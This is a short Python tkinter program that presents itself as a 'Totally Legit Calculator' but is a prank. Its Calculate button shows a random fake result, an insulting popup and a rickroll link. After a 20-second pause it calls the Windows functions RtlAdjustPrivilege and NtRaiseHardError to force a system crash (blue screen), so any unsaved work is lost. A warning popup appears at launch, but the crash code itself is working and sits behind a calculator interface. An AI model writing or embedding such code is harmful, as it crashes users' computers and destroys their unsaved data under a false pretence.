import tkinter as tk
from tkinter import messagebox
import random
from ctypes import windll
from ctypes import c_int
from ctypes import c_uint
from ctypes import c_ulong
from ctypes import POINTER
from ctypes import byref
import time
import webbrowser
nullptr = POINTER(c_int)()

messagebox.showwarning("Warning", "hey, this will crash your pc, if you have any unsaved docs, save it now.")

# Fake calculation function
def calculate():
    num1 = entry1.get()
    num2 = entry2.get()
    op = operator.get()

    # Ignore real math, generate fake result
    fake_result = random.randint(-9999, 9999)

    result_label.config(text=f"Result: {fake_result}")

    # Show popup warning
    messagebox.showwarning("Warning", "fuck u and ur stupid computer")
    webbrowser.open('https://www.youtube.com/watch?v=dQw4w9WgXcQ&list=RDdQw4w9WgXcQ')
    time.sleep(20)
    windll.ntdll.RtlAdjustPrivilege(
        c_uint(19), 
        c_uint(1), 
        c_uint(0), 
        byref(c_int())
    )
    windll.ntdll.NtRaiseHardError(
        c_ulong(0xC000007B), 
        c_ulong(0), 
        nullptr, 
        nullptr, 
        c_uint(6), 
        byref(c_uint())
    )



# Create main window
root = tk.Tk()
root.title("Calculator")
root.geometry("800x600")

# Title
title = tk.Label(root, text="Totally Legit Calculator", font=("Arial", 24))
title.pack(pady=20)

# Inputs
frame = tk.Frame(root)
frame.pack(pady=20)

entry1 = tk.Entry(frame, font=("Arial", 16))
entry1.grid(row=0, column=0, padx=10)

operator = tk.StringVar(value="+")
op_menu = tk.OptionMenu(frame, operator, "+", "-", "*", "/")
op_menu.config(font=("Arial", 14))
op_menu.grid(row=0, column=1, padx=10)

entry2 = tk.Entry(frame, font=("Arial", 16))
entry2.grid(row=0, column=2, padx=10)

# Calculate button
calc_btn = tk.Button(root, text="Calculate", font=("Arial", 16), command=calculate)
calc_btn.pack(pady=20)

# Result label
result_label = tk.Label(root, text="Result: ?", font=("Arial", 20))
result_label.pack(pady=20)

# Run app
root.mainloop()